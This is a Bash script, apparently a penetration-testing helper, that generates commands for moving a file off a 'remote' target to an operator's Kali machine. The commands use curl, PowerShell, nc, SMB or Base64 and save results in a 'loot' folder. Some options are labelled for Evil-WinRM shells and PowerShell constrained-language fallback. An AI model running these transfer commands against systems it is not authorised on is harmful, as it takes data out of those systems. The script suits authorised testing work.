#!/usr/bin/env bash
# Standalone command generator. Runs no servers or file transfers itself.
set -euo pipefail

usage() {
  printf '%s\n' \
    'Usage: bash remote_fetch.sh [--mode pull|push] [--method http|nc|b64] [--ip HOST] [--port PORT] [--file PATH] [--os linux|windows] [--start|--no-start]' \
    '' \
    'Generate serve/receive and transfer command pairs for Pull or Push mode.' \
    'In Push mode, can also start the local receiver directly on this machine.' \
    'Omit options to enter the missing values interactively.' \
    '' \
    '  --mode MODE     Transfer mode: pull (Remote serves -> Local downloads)' \
    '                                 push (Local receives <- Remote uploads)' \
    '  --method TYPE   Push method:   http (Python3 receiver), nc (Netcat), or b64 (Base64 stdout)' \
    '  --ip HOST       Server IP/hostname (Remote IP in pull; Local/Kali IP in push)' \
    '  --port PORT     Listening port on the server side (default: 8000)' \
    '  --file PATH     Full path to the file on the remote machine' \
    '  --os OS         Remote OS: linux or windows' \
    '  --start         Push mode: start local receiver immediately without prompting' \
    '  --no-start      Push mode: only print commands without starting receiver' \
    '  -h, --help      Show this help' \
    '' \
    'Local requirements: Bash 4+. No companion files required.' \
    'Generated commands require the indicated tools on the machine where you run them.'
}

die() { printf 'Error: %s\n' "$*" >&2; exit 2; }

prompt() {
  local label="$1" default="${2:-}"
  printf '\n%s' "$label" >&2
  if [[ -n "$default" ]]; then printf ' [Enter for %s]' "$default" >&2; fi
  printf ': ' >&2
  IFS= read -r REPLY || die 'Input ended before all required values were provided.'
  REPLY="${REPLY:-$default}"
}

valid_port() {
  [[ "$1" =~ ^[0-9]{1,5}$ ]] && (( 10#$1 >= 1 && 10#$1 <= 65535 ))
}

# Quote generated commands without executing or evaluating user input.
sh_quote() { local value="${1//\'/\'\\\'\'}"; printf "'%s'" "$value"; }
ps_quote() { local value="${1//\'/\'\'}"; printf "'%s'" "$value"; }
cmd_quote() { printf '"%s"' "$1"; }
url_encode() {
  local LC_ALL=C value="$1" char hex i
  for ((i=0; i<${#value}; i++)); do
    char="${value:i:1}"
    case "$char" in
      [a-zA-Z0-9.~_-]) printf '%s' "$char" ;;
      *) printf -v hex '%02X' "'$char"; printf '%%%s' "$hex" ;;
    esac
  done
}

gen_token() {
  if [[ -r /dev/urandom ]] && command -v od >/dev/null 2>&1; then
    od -An -tx1 -N12 /dev/urandom | tr -d ' \n'
  else
    printf '%04x%04x%04x%04x' "$RANDOM" "$RANDOM" "$RANDOM" "$RANDOM"
  fi
}

detect_local_ip() {
  if command -v ip >/dev/null 2>&1; then
    local tun_ip
    tun_ip="$(ip -4 addr show tun0 2>/dev/null | awk '/inet / {print $2}' | cut -d/ -f1 | head -n 1 || true)"
    if [[ -n "$tun_ip" ]]; then
      printf '%s' "$tun_ip"
      return
    fi
    ip -o -4 addr show 2>/dev/null | awk '$2 != "lo" {print $4}' | cut -d/ -f1 | head -n 1 || true
  fi
}

option() { printf '\n  %s\n    %s\n' "$1" "$2"; }

mode='' method='' server_ip='' port='' remote_filepath='' remote_os='' start_receiver=''
while (( $# )); do
  case "$1" in
    -h|--help) usage; exit 0 ;;
    --start) start_receiver=yes; shift ;;
    --no-start) start_receiver=no; shift ;;
    --mode|--method|--ip|--local-ip|--port|--file|--os)
      (( $# >= 2 )) || die "Missing value for $1"
      [[ -n "$2" && "$2" != --* ]] || die "Missing value for $1"
      case "$1" in
        --mode) mode="$2" ;;
        --method) method="$2" ;;
        --ip|--local-ip) server_ip="$2" ;;
        --port) port="$2" ;;
        --file) remote_filepath="$2" ;;
        --os) remote_os="$2" ;;
      esac
      shift 2 ;;
    --mode=*) mode="${1#*=}"; [[ -n "$mode" ]] || die 'Missing value for --mode'; shift ;;
    --method=*) method="${1#*=}"; [[ -n "$method" ]] || die 'Missing value for --method'; shift ;;
    --ip=*) server_ip="${1#*=}"; [[ -n "$server_ip" ]] || die 'Missing value for --ip'; shift ;;
    --local-ip=*) server_ip="${1#*=}"; [[ -n "$server_ip" ]] || die 'Missing value for --local-ip'; shift ;;
    --port=*) port="${1#*=}"; [[ -n "$port" ]] || die 'Missing value for --port'; shift ;;
    --file=*) remote_filepath="${1#*=}"; [[ -n "$remote_filepath" ]] || die 'Missing value for --file'; shift ;;
    --os=*) remote_os="${1#*=}"; [[ -n "$remote_os" ]] || die 'Missing value for --os'; shift ;;
    *) die "Unknown argument: $1" ;;
  esac
done

if (( BASH_VERSINFO[0] < 4 )); then die 'Bash 4 or newer is required.'; fi
if [[ -n "$mode" && "$mode" != pull && "$mode" != push ]]; then
  die '--mode must be pull or push.'
fi
if [[ -n "$method" && "$method" != http && "$method" != nc && "$method" != b64 ]]; then
  die '--method must be http, nc, or b64.'
fi
if [[ -n "$port" ]]; then valid_port "$port" || die 'Port must be from 1 to 65535.'; fi
if [[ -n "$remote_os" && "$remote_os" != linux && "$remote_os" != windows ]]; then
  die '--os must be linux or windows.'
fi

printf '\nRemote Fetch (srvf) — standalone Bash\n'

while [[ -z "$mode" ]]; do
  printf '\nSelect Transfer Mode:\n' >&2
  printf '  [1] Pull  (Server on REMOTE machine | Connection: Local -> Remote)\n' >&2
  printf '  [2] Push  (Server on LOCAL/Kali     | Connection: Remote -> Local)\n' >&2
  prompt 'Enter number' 1
  case "$REPLY" in
    1) mode=pull ;;
    2) mode=push ;;
    *) printf 'Invalid selection. Enter 1 or 2.\n' >&2 ;;
  esac
done

if [[ "$mode" == push ]]; then
  while [[ -z "$method" ]]; do
    printf '\nPush Transfer Method:\n' >&2
    printf '  [1] HTTP POST (Python3 receiver on Kali + PowerShell/curl on target)\n' >&2
    printf '  [2] Netcat    (nc receiver on Kali + nc/nc64 on target)\n' >&2
    printf '  [3] Base64    (Terminal stdout fallback — when all outbound ports are blocked)\n' >&2
    prompt 'Enter number' 1
    case "$REPLY" in
      1) method=http ;;
      2) method=nc ;;
      3) method=b64 ;;
      *) printf 'Invalid selection. Enter 1, 2, or 3.\n' >&2 ;;
    esac
  done
fi

if [[ "$mode" == pull || "$method" != b64 ]]; then
  if [[ -z "$server_ip" ]]; then
    if [[ "$mode" == pull ]]; then
      prompt 'Remote machine IP / hostname (where server runs)'
    else
      default_local_ip="$(detect_local_ip)"
      prompt 'Local (Kali) IP / hostname (where receiver runs)' "$default_local_ip"
    fi
    server_ip="$REPLY"
  fi
  [[ -n "$server_ip" ]] || die 'IP address is required.'

  while [[ -z "$port" ]]; do
    if [[ "$mode" == pull ]]; then
      prompt 'Port to host on the REMOTE machine' 8000
    else
      prompt 'Port to listen on the LOCAL (Kali) receiver' 8080
    fi
    if valid_port "$REPLY"; then port="$REPLY"; else printf 'Invalid port. Enter 1-65535.\n' >&2; fi
  done
  port="$((10#$port))"
fi

if [[ -z "$remote_filepath" ]]; then
  prompt 'File path + filename on the REMOTE machine (e.g. C:\Temp\file.zip or /tmp/file.tar.gz)'
  remote_filepath="$REPLY"
fi
[[ -n "$remote_filepath" ]] || die 'File path is required.'

while [[ -z "$remote_os" ]]; do
  printf '\nRemote machine OS:\n  [1] Linux / Unix\n  [2] Windows\n' >&2
  prompt 'Enter number'
  case "$REPLY" in
    1) remote_os=linux ;; 2) remote_os=windows ;;
    *) printf 'Invalid selection. Enter 1 or 2.\n' >&2 ;;
  esac
done

for value in "$server_ip" "$remote_filepath"; do
  [[ "$value" != *$'\n'* && "$value" != *$'\r'* ]] || die 'Inputs must be a single line.'
done
if [[ -n "$server_ip" ]]; then
  [[ "$server_ip" != -* && "$server_ip" != *[[:space:]/]* ]] || die 'Enter an IP address or hostname, without a scheme or path.'
fi

if [[ "$remote_os" == windows ]]; then
  normalized_path="${remote_filepath//\\//}"
  [[ "$remote_filepath" != *'"'* ]] || die 'Windows file paths cannot contain double quotes.'
else
  normalized_path="$remote_filepath"
fi
if [[ "$normalized_path" == */* ]]; then
  remote_filename="${normalized_path##*/}"
  remote_dir="${normalized_path%/*}"
  remote_dir="${remote_dir:-/}"
  if [[ "$remote_os" == windows ]]; then
    remote_dir="${remote_dir//\//\\}"
    [[ "$remote_dir" != ?: ]] || remote_dir+='\'
  fi
else
  remote_dir=.
  remote_filename="$normalized_path"
fi
[[ -n "$remote_filename" && "$remote_filename" != . && "$remote_filename" != .. ]] || die 'Specify a file, not a directory.'

q_dir="$(sh_quote "$remote_dir")"
q_filename="$(sh_quote "$remote_filename")"
q_filepath="$(sh_quote "$remote_filepath")"
ps_dir="$(ps_quote "$remote_dir")"
ps_filename="$(ps_quote "$remote_filename")"
ps_filepath="$(ps_quote "$remote_filepath")"
url_host="$server_ip"
if [[ "$url_host" == *:* && "$url_host" != \[*\] ]]; then url_host="[$url_host]"; fi
encoded_filename="$(url_encode "$remote_filename")"

if [[ "$mode" == pull ]]; then
  http_url="http://$url_host:$port/$encoded_filename"
  ftp_url="ftp://$url_host:$port/$encoded_filename"

  printf '\n================================================================\n'
  printf 'Mode:       PULL (Remote serves -> Local downloads)\n'
  printf 'Server on:  REMOTE (%s:%s)\n' "$server_ip" "$port"
  printf 'Direction:  Local (Kali) -> Remote\n'
  printf 'Full URL:   %s\n' "$http_url"
  printf 'Note:       Pull mode generates download commands only; it does NOT accept HTTP POST uploads.\n'
  printf '================================================================\n'

  printf '\nSTEP 1 — Run on the REMOTE machine (starts the server)\n(Pick one based on the tools available.)\n'
  if [[ "$remote_os" == linux ]]; then
    option 'Python3 HTTP (built-in)' "cd -- $q_dir && python3 -m http.server $port"
    option 'Python2 HTTP (built-in)' "cd -- $q_dir && python2 -m SimpleHTTPServer $port"
    option 'PHP HTTP (if installed)' "cd -- $q_dir && php -S 0.0.0.0:$port"
    option 'Ruby HTTP (if installed)' "cd -- $q_dir && ruby -run -e httpd . -p $port"
    option 'Busybox HTTP (if installed)' "cd -- $q_dir && busybox httpd -f -p $port"
    option 'Netcat (Raw TCP)' "cd -- $q_dir && nc -lp $port < $q_filename"
    option 'Python3 FTP (requires pyftpdlib)' "python3 -m pyftpdlib -p $port -d $q_dir"
    option 'Impacket SMB (requires impacket; port 445)' "impacket-smbserver -smb2support loot $q_dir"
  else
    cmd_dir="$(cmd_quote "$remote_dir")"
    cmd_filename="$(cmd_quote "$remote_filename")"
    option 'Python3 HTTP (CMD; if installed)' "cd /d $cmd_dir && python -m http.server $port"
    option 'PHP HTTP (CMD; if installed)' "cd /d $cmd_dir && php -S 0.0.0.0:$port"
    # A literal template keeps PowerShell variables out of Bash expansion.
    # Serve the selected file only; URL paths never become filesystem paths.
    IFS= read -r ps_http <<'POWERSHELL'
$l=[Net.Sockets.TcpListener]%s;$l.Start();try{while($true){$c=$l.AcceptTcpClient();try{$s=$c.GetStream();$b=New-Object byte[] 4096;$n=$s.Read($b,0,$b.Length);$req=[Text.Encoding]::ASCII.GetString($b,0,$n);$path=[Uri]::UnescapeDataString(($req.Split(' ')[1].Split('?')[0]));$f=Join-Path %s %s;if($path -ceq ('/'+%s) -and (Test-Path -LiteralPath $f -PathType Leaf)){$data=[IO.File]::ReadAllBytes($f);$h="HTTP/1.1 200 OK`r`nContent-Length: $($data.Length)`r`nConnection: close`r`n`r`n";$hb=[Text.Encoding]::ASCII.GetBytes($h);$s.Write($hb,0,$hb.Length);$s.Write($data,0,$data.Length)}else{$hb=[Text.Encoding]::ASCII.GetBytes("HTTP/1.1 404 Not Found`r`nContent-Length: 0`r`nConnection: close`r`n`r`n");$s.Write($hb,0,$hb.Length)}}finally{$c.Close()}}}finally{$l.Stop()}
POWERSHELL
    printf -v ps_http "$ps_http" "$port" "$ps_dir" "$ps_filename" "$ps_filename"
    option 'PowerShell HTTP (No-Admin)' "$ps_http"
    netcat_cmd=".\nc64.exe -lp $port < $cmd_filename"
    option 'Netcat (PowerShell; binary-safe CMD redirection)' "Set-Location -LiteralPath $ps_dir; cmd /c $(ps_quote "$netcat_cmd")"
    option 'Netcat (CMD fallback)' "cd /d $cmd_dir && .\nc64.exe -lp $port < $cmd_filename"
    option 'Native SMB Share (Admin; port 445)' "New-SmbShare -Name 'loot' -Path $ps_dir -FullAccess 'Everyone'"
  fi

  printf '\nSTEP 2 — Run on YOUR (local) machine (downloads the file)\n'
  printf '\nHTTP Options:\n'
  option wget "wget -q --show-progress -O $q_filename $(sh_quote "$http_url")"
  option curl "curl -fsSL $(sh_quote "$http_url") -o $q_filename"
  printf '\nNetcat Options:\n'
  option netcat "nc $(sh_quote "$server_ip") $port > $q_filename"
  printf '\nSMB Options (uses port 445, not the HTTP/Netcat port):\n'
  smb_filename="${remote_filename//\\/\\\\}"
  smb_filename="${smb_filename//\"/\\\"}"
  smb_get="get \"$smb_filename\" \"$smb_filename\""
  option smbclient "smbclient $(sh_quote "//$url_host/loot") -c $(sh_quote "$smb_get")"
  option mount "sudo mount -t cifs $(sh_quote "//$url_host/loot") /mnt -o guest && cp -- $(sh_quote "/mnt/$remote_filename") ."
  if [[ "$remote_os" == linux ]]; then
    printf '\nFTP Options:\n'
    option 'wget (ftp)' "wget --no-passive-ftp $(sh_quote "$ftp_url") -O $q_filename"
    option 'curl (ftp)' "curl -u anonymous:anonymous $(sh_quote "$ftp_url") -o $q_filename"
  fi
  printf '\nRemote:     %s:%s\nFile:       %s\nLocal save: ./%s\n\n' "$server_ip" "$port" "$remote_filepath" "$remote_filename"

else
  sudo_prefix=""
  if [[ -n "$port" ]] && (( port < 1024 )); then
    sudo_prefix="sudo "
  fi

  if [[ "$method" == b64 ]]; then
    printf '\n================================================================\n'
    printf 'Mode:       PUSH — Base64 (Terminal stdout -> Local decode)\n'
    printf 'Direction:  Remote terminal -> Local (Kali)\n'
    printf 'Save Path:  ./loot/%s\n' "$remote_filename"
    printf 'Note:       Fallback for small files when all outbound ports are blocked.\n'
    printf '================================================================\n'

    printf '\nRun on the REMOTE machine (prints chunked base64 to terminal):\n'
    if [[ "$remote_os" == windows ]]; then
      ps_b64="\$b=[IO.File]::ReadAllBytes($ps_filepath);\"Bytes: \$(\$b.Length)\";\$s=[Convert]::ToBase64String(\$b);\"===BEGIN_B64===\";for(\$i=0;\$i -lt \$s.Length;\$i+=1000){\$s.Substring(\$i,[Math]::Min(1000,\$s.Length-\$i))};\"===END_B64===\""
      option 'PowerShell (1000-char chunks + markers)' "$ps_b64"
      option 'CMD (certutil fallback)' "certutil -encode $(cmd_quote "$remote_filepath") \"%TEMP%\\b64.tmp\" && type \"%TEMP%\\b64.tmp\" && del \"%TEMP%\\b64.tmp\""
    else
      option 'Linux (base64 1000-char wrap + markers)' "wc -c < $q_filepath && echo '===BEGIN_B64===' && base64 -w 1000 $q_filepath && echo '===END_B64==='"
    fi

    printf '\nVerify checksum after decode:\n'
    if [[ "$remote_os" == windows ]]; then
      printf '  Remote (PowerShell): (Get-FileHash -LiteralPath %s -Algorithm SHA256).Hash.ToLower()\n' "$ps_filepath"
    else
      printf '  Remote (Linux):      sha256sum %s\n' "$q_filepath"
    fi
    printf '  Local  (Kali):       sha256sum %s\n' "$(sh_quote "loot/$remote_filename")"

    if [[ -z "$start_receiver" ]]; then
      prompt "Paste base64 now on Kali to decode into loot/$remote_filename? (Y/n)" Y
      case "$REPLY" in
        [nN]*) start_receiver=no ;;
        *) start_receiver=yes ;;
      esac
    fi

    if [[ "$start_receiver" == yes ]]; then
      mkdir -p loot
      printf '\n[*] Paste base64 below (end with ===END_B64=== or Ctrl+D):\n'
      b64_buf=""
      while IFS= read -r line; do
        line="${line//$'\r'/}"
        [[ "$line" == "===END_B64===" || "$line" == "-----END CERTIFICATE-----" ]] && break
        [[ "$line" == "===BEGIN_B64===" || "$line" == "-----BEGIN CERTIFICATE-----" ]] && continue
        b64_buf+="${line//[[:space:]]/}"
      done
      [[ -n "$b64_buf" ]] || die 'No base64 data received.'
      printf '%s' "$b64_buf" | base64 -d > "loot/$remote_filename" || die 'Base64 decode failed (check for missing/corrupted characters).'
      saved_bytes="$(wc -c < "loot/$remote_filename" | tr -d '[:space:]')"
      saved_sha="$(sha256sum "loot/$remote_filename" | awk '{print $1}')"
      printf '\n[+] Saved loot/%s (%s bytes) sha256=%s\n\n' "$remote_filename" "$saved_bytes" "$saved_sha"
    else
      printf '\nManual local decode command (paste base64, then Ctrl+D):\n'
      option 'Base64 Decode' "mkdir -p loot && grep -vE '^(===|-----)' | tr -d '\\r\\n ' | base64 -d > $(sh_quote "loot/$remote_filename")"
    fi

  elif [[ "$method" == http ]]; then
    auth_token="$(gen_token)"
    push_url="http://$url_host:$port/upload/$encoded_filename"

    printf '\n================================================================\n'
    printf 'Mode:       PUSH — HTTP POST (Local receives <- Remote uploads)\n'
    printf 'Server on:  LOCAL / Kali (%s:%s)\n' "$server_ip" "$port"
    printf 'Direction:  Remote -> Local (Kali)\n'
    printf 'Full URL:   %s\n' "$push_url"
    printf 'Auth Token: %s\n' "$auth_token"
    printf 'Save Dir:   ./loot/ (fixed directory; path traversal blocked)\n'
    printf 'Max Size:   100 MiB (104857600 bytes)\n'
    printf 'Note:       Receiver MUST accept raw HTTP POST body; standard python3 -m http.server does NOT work.\n'
    printf '            For untrusted networks, wrap with HTTPS (e.g. reverse proxy / TLS).\n'
    printf '================================================================\n'

    printf '\nRun on the REMOTE machine (pick ONE to push the file to Kali):\n'
    if [[ "$remote_os" == windows ]]; then
      ps_push_url="$(ps_quote "$push_url")"
      ps_token="$(ps_quote "$auth_token")"
      ps_cmd="try{\$wc=New-Object Net.WebClient;\$wc.Headers.Add('X-Auth-Token',$ps_token);\$b=[IO.File]::ReadAllBytes($ps_filepath);[Text.Encoding]::ASCII.GetString(\$wc.UploadData($ps_push_url,'POST',\$b))}catch{\$_.Exception.Message}"
      option 'PowerShell (Net.WebClient UploadData)' "$ps_cmd"
      option 'CMD only (cmd.exe — do NOT run inside PowerShell)' "powershell -NoP -Command $(cmd_quote "$ps_cmd")"
      curl_push_cmd="curl.exe -fsS -X POST -H $(cmd_quote "X-Auth-Token: $auth_token") --data-binary @$(cmd_quote "$remote_filepath") $(cmd_quote "$push_url")"
      option 'Windows curl.exe (CLM fallback)' "$curl_push_cmd"
      option 'Windows curl.exe via cmd /c (Evil-WinRM / PS> safe)' "cmd /c $(ps_quote "$curl_push_cmd")"
    else
      option 'curl (Raw POST)' "curl -fsS -X POST -H $(sh_quote "X-Auth-Token: $auth_token") --data-binary @${q_filepath} $(sh_quote "$push_url")"
      option 'wget (Raw POST)' "wget -qO- --header=$(sh_quote "X-Auth-Token: $auth_token") --post-file=${q_filepath} $(sh_quote "$push_url")"
    fi

    printf '\nVerify checksum after upload:\n'
    if [[ "$remote_os" == windows ]]; then
      printf '  Remote (PowerShell): (Get-FileHash -LiteralPath %s -Algorithm SHA256).Hash.ToLower()\n' "$ps_filepath"
    else
      printf '  Remote (Linux):      sha256sum %s\n' "$q_filepath"
    fi
    printf '  Local  (Kali):       sha256sum %s\n' "$(sh_quote "loot/$remote_filename")"

    if [[ -z "$start_receiver" ]]; then
      prompt "Start local HTTP receiver now on 0.0.0.0:$port? (Y/n)" Y
      case "$REPLY" in
        [nN]*) start_receiver=no ;;
        *) start_receiver=yes ;;
      esac
    fi

    if [[ "$start_receiver" == yes ]]; then
      command -v python3 >/dev/null 2>&1 || die 'python3 is required to start the HTTP receiver.'
      if (( port < 1024 && EUID != 0 )); then
        die "Port $port requires root. Re-run with sudo or use a port >= 1024."
      fi
      mkdir -p loot
      printf '\n[*] Listening on 0.0.0.0:%s (saving to ./loot/) ... Press Ctrl+C to stop.\n\n' "$port"
      exec python3 -c "
from http.server import BaseHTTPRequestHandler, HTTPServer
import hashlib, os
os.makedirs('loot', exist_ok=True)
T = '${auth_token}'
M = 104857600
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        if self.headers.get('X-Auth-Token') != T:
            self.send_error(403, 'Forbidden'); return
        if not self.path.startswith('/upload/'):
            self.send_error(404, 'Not Found'); return
        n = int(self.headers.get('Content-Length', -1))
        if n < 0 or n > M:
            self.send_error(413, 'Invalid or oversized payload'); return
        dest = os.path.join('loot', os.path.basename(self.path[8:].split('?')[0]) or 'upload.bin')
        data = self.rfile.read(n)
        with open(dest, 'wb') as f:
            f.write(data)
        print(f'[+] Saved {dest} ({len(data)} bytes) sha256={hashlib.sha256(data).hexdigest()}', flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
try:
    HTTPServer(('0.0.0.0', ${port}), H).serve_forever()
except OSError as e:
    print(f'[!] Failed to bind port ${port}: {e}', flush=True)
    raise SystemExit(1)
except KeyboardInterrupt:
    print('\n[*] Stopped.', flush=True)
"
    else
      py_receiver="${sudo_prefix}python3 -c \"exec(\\\"from http.server import BaseHTTPRequestHandler,HTTPServer\\nimport hashlib,os\\nos.makedirs('loot',exist_ok=True)\\nT='${auth_token}';M=104857600\\nclass H(BaseHTTPRequestHandler):\\n def do_POST(self):\\n  if self.headers.get('X-Auth-Token')!=T:self.send_error(403);return\\n  if not self.path.startswith('/upload/'):self.send_error(404);return\\n  n=int(self.headers.get('Content-Length',-1))\\n  if n<0 or n>M:self.send_error(413);return\\n  dest=os.path.join('loot',os.path.basename(self.path[8:].split('?')[0]) or 'upload.bin')\\n  data=self.rfile.read(n);open(dest,'wb').write(data)\\n  print(f'[+] Saved {dest} ({len(data)} bytes) sha256={hashlib.sha256(data).hexdigest()}')\\n  self.send_response(200);self.end_headers();self.wfile.write(b'OK')\\nHTTPServer(('0.0.0.0',${port}),H).serve_forever()\\\")\""
      printf '\nManual local receiver command:\n'
      option 'Python3 Raw-POST Receiver' "$py_receiver"
    fi
  else
    printf '\n================================================================\n'
    printf 'Mode:       PUSH — Netcat (Local receives <- Remote sends)\n'
    printf 'Server on:  LOCAL / Kali (%s:%s)\n' "$server_ip" "$port"
    printf 'Direction:  Remote -> Local (Kali)\n'
    printf 'Save Path:  ./loot/%s\n' "$remote_filename"
    printf 'Note:       Raw TCP stream without encryption or authentication.\n'
    printf '================================================================\n'

    printf '\nRun on the REMOTE machine (sends the file to Kali):\n'
    if [[ "$remote_os" == windows ]]; then
      nc_push_cmd=".\\nc64.exe $server_ip $port < $(cmd_quote "$remote_filepath")"
      option 'Netcat (PowerShell; via cmd /c redirection)' "cmd /c $(ps_quote "$nc_push_cmd")"
      option 'Netcat (CMD)' "$nc_push_cmd"
    else
      option 'Netcat (Linux)' "nc $(sh_quote "$server_ip") $port < $q_filepath"
    fi

    printf '\nVerify checksum after transfer:\n'
    if [[ "$remote_os" == windows ]]; then
      printf '  Remote (PowerShell): (Get-FileHash -LiteralPath %s -Algorithm SHA256).Hash.ToLower()\n' "$ps_filepath"
    else
      printf '  Remote (Linux):      sha256sum %s\n' "$q_filepath"
    fi
    printf '  Local  (Kali):       sha256sum %s\n' "$(sh_quote "loot/$remote_filename")"

    if [[ -z "$start_receiver" ]]; then
      prompt "Start local Netcat listener now on port $port? (Y/n)" Y
      case "$REPLY" in
        [nN]*) start_receiver=no ;;
        *) start_receiver=yes ;;
      esac
    fi

    if [[ "$start_receiver" == yes ]]; then
      command -v nc >/dev/null 2>&1 || die 'nc is required to start the Netcat listener.'
      if (( port < 1024 && EUID != 0 )); then
        die "Port $port requires root. Re-run with sudo or use a port >= 1024."
      fi
      mkdir -p loot
      printf '\n[*] Listening on 0.0.0.0:%s -> loot/%s ... Press Ctrl+C to stop.\n\n' "$port" "$remote_filename"
      exec nc -lnvp "$port" > "loot/$remote_filename"
    else
      printf '\nManual local listener command:\n'
      option 'Netcat Receiver' "${sudo_prefix}mkdir -p loot && nc -lnvp $port > $(sh_quote "loot/$remote_filename")"
    fi
  fi
fi
